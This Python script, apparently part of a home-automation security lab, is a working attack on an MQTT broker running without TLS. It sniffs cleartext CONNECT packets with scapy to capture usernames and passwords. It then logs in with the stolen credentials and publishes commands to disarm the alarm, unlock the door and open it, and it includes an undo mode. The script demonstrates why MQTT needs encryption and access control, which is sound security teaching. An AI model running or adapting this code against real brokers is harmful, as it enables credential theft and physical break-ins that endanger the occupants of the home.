#!/usr/bin/env python3
"""
Attack 1/5: no-TLS + no-ACL house takeover (MQTT 3.1/3.1.1).

  1. SNIFF. With no TLS, every MQTT CONNECT crosses the wire in cleartext. A
     passive capture on tcp/<PORT> yields a real username + password.
  2. TAKEOVER. Connecting with the sniffed creds, the attacker does DISARM the alarm, UNLOCK and OPEN
     the door.

Usage:
  # read-only: sniff creds live
  uv run python3 no_tls_takeover.py

  # full break-in: disarm, unlock, open
  uv run python3 no_tls_takeover.py --takeover

  # undo
  uv run python3 no_tls_takeover.py --user owner --takeover --restore
  # (--user reads the password from $MQTT_TAKEOVER_PASSWORD or prompts)
"""

import argparse
import getpass
import os
import sys
import threading
from typing import Any, Dict, List, Optional, Tuple

from attacks.attacks_utils import make_client
from attacks.attack1_authentication_without_encryption.mqtt_connect_parser import Creds, parse_connect

BROKER_IP: str = "192.168.0.16"
PORT: int = 1883                         # plaintext -- no TLS in this scenario

IFACE: Optional[str] = "en0"             # live-sniff interface
SNIFF_COUNT: int = 1                     # stop sniffing after this many distinct creds
SNIFF_TIMEOUT: int = 120                 # live-sniff timeout, seconds

# (topic, payload) command steps. Disarm BEFORE opening a locked door.
TAKEOVER_SEQUENCE: List[Tuple[str, str]] = [
    ("smarthome/alarm/actions", "DISARM"),
    ("smarthome/door/lock", "UNLOCK"),
    ("smarthome/door/position", "OPEN"),
]
# Undo. LOCK is rejected while the door is open, so CLOSE first.
RESTORE_SEQUENCE: List[Tuple[str, str]] = [
    ("smarthome/door/position", "CLOSED"),
    ("smarthome/door/lock", "LOCK"),
    ("smarthome/alarm/actions", "ARM"),
    ("smarthome/led/actions", "OFF"),
]

QOS: int = 1
CONNECT_TIMEOUT: int = 10
PUB_TIMEOUT: int = 5


def _creds_from_packet(pkt) -> Optional[Creds]:
    from scapy.packet import Raw
    if not pkt.haslayer(Raw):
        return None
    creds = parse_connect(bytes(pkt[Raw].load))
    if creds and creds[0]:          # only CONNECTs that actually carry a username
        return creds
    return None

def sniff_live(iface: Optional[str], count: int, timeout: int) -> Dict[str, Optional[str]]:
    """Live-capture MQTT CONNECTs on tcp/<PORT> and return {username: password}."""
    from scapy.all import sniff

    found: Dict[str, Optional[str]] = {}

    def cb(pkt) -> None:
        creds = _creds_from_packet(pkt)
        if creds and creds[0] not in found:
            found[creds[0]] = creds[1]
            print(f"[sniff] captured cleartext CONNECT creds -> {creds[0]!r}:{creds[1]!r}", file=sys.stderr, flush=True)

    print(f"[sniff] listening on {iface or 'default iface'} for CONNECTs to tcp/{PORT} " 
          f"(up to {count}, {timeout}s)...", file=sys.stderr, flush=True)
    sniff(iface=iface, filter=f"tcp port {PORT}", prn=cb, store=False, timeout=timeout, stop_filter=lambda _p: len(found) >= count)
    return found

def _teardown(client) -> None:
    if client is None:
        return
    try:
        client.loop_stop()
        client.disconnect()
    except Exception:
        pass

def connect_plaintext(user: str, password: Optional[str]):
    """Connect to the broker over PLAINTEXT with sniffed/given creds (no TLS)."""
    state: Dict[str, Any] = {"rc": None}
    ev = threading.Event()

    def on_connect(client, userdata, flags, reason_code, properties):
        state["rc"] = reason_code
        ev.set()

    client = make_client(user, password, client_id="", ca_file_path=None)  # "" -> broker assigns; CA_FILE=None -> cleartext
    client.on_connect = on_connect
    try:
        client.connect(BROKER_IP, PORT, keepalive=60)
    except Exception as e:
        print(f"[takeover] FAILED to connect: {type(e).__name__}: {e}", file=sys.stderr, flush=True)
        return None
    client.loop_start()
    if not ev.wait(CONNECT_TIMEOUT):
        print(f"[takeover] no CONNACK within {CONNECT_TIMEOUT}s", file=sys.stderr, flush=True)
        _teardown(client)
        return None
    rc = state["rc"]
    if rc.is_failure:
        print(f"[takeover] authentication REFUSED: {rc}", file=sys.stderr, flush=True)
        _teardown(client)
        return None
    print(f"[takeover] authenticated to {BROKER_IP}:{PORT} as {user!r} ({rc}).", file=sys.stderr, flush=True)
    return client

def run_sequence(client, sequence: List[Tuple[str, str]], label: str) -> None:
    for topic, payload in sequence:
        info = client.publish(topic, payload=payload, qos=QOS, retain=False)
        try:
            info.wait_for_publish(timeout=PUB_TIMEOUT)
            ok = info.is_published()
        except Exception:
            ok = False
        print(f"[{label}] {topic} <- {payload!r} {'sent' if ok else 'NOT confirmed'}", file=sys.stderr, flush=True)

def obtain_creds(args: argparse.Namespace) -> Optional[Creds]:
    if args.user:
        pw = args.password or os.environ.get("MQTT_TAKEOVER_PASSWORD") \
            or getpass.getpass(f"MQTT password for {args.user!r}: ")
        return args.user, pw
    found = sniff_live(IFACE, SNIFF_COUNT, SNIFF_TIMEOUT)
    if not found:
        return None
    user = next(iter(found))
    return user, found[user]

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="no-TLS + no-ACL house takeover (sniff creds, then control the house)")
    p.add_argument("--user", help="skip sniffing; use this username")
    p.add_argument("--password", help="password for --user (else $MQTT_TAKEOVER_PASSWORD / prompt)")
    p.add_argument("--takeover", action="store_true", help="actuate the break-in: DISARM -> UNLOCK -> OPEN")
    p.add_argument("--restore", action="store_true", help="undo: CLOSE -> LOCK -> ARM -> LED OFF")
    return p.parse_args()

def main() -> int:
    args = parse_args()

    print("=" * 50, file=sys.stderr, flush=True)
    print(" no-TLS + no-ACL house takeover — LAB USE ONLY", file=sys.stderr, flush=True)
    print(f" Target : {BROKER_IP}:{PORT} (plaintext)", file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    actuating = args.takeover or args.restore

    creds = obtain_creds(args)
    if creds is None or not creds[0]:
        print("[ABORT] no credentials captured. Ensure a device/user CONNECTs while "
              "sniffing, that you can see the traffic, and "
              "that the broker is the no-TLS scenario on tcp/%d." % PORT, file=sys.stderr, flush=True)
        return 1

    user, password = creds
    client = connect_plaintext(user, password)
    if client is None:
        return 1

    try:
        if args.restore:
            print("[restore] undoing: CLOSE -> LOCK -> ARM -> LED OFF.", file=sys.stderr, flush=True)
            run_sequence(client, RESTORE_SEQUENCE, "restore")
        if args.takeover:
            print("[WARNING] actuating break-in now: DISARM -> UNLOCK -> OPEN. Undo with --restore.", file=sys.stderr, flush=True)
            run_sequence(client, TAKEOVER_SEQUENCE, "takeover")
        if not actuating:
            print("[read-only] done. Add --takeover to actuate, or --restore to undo.", file=sys.stderr, flush=True)
    finally:
        _teardown(client)
    return 0

if __name__ == "__main__":
    sys.exit(main())
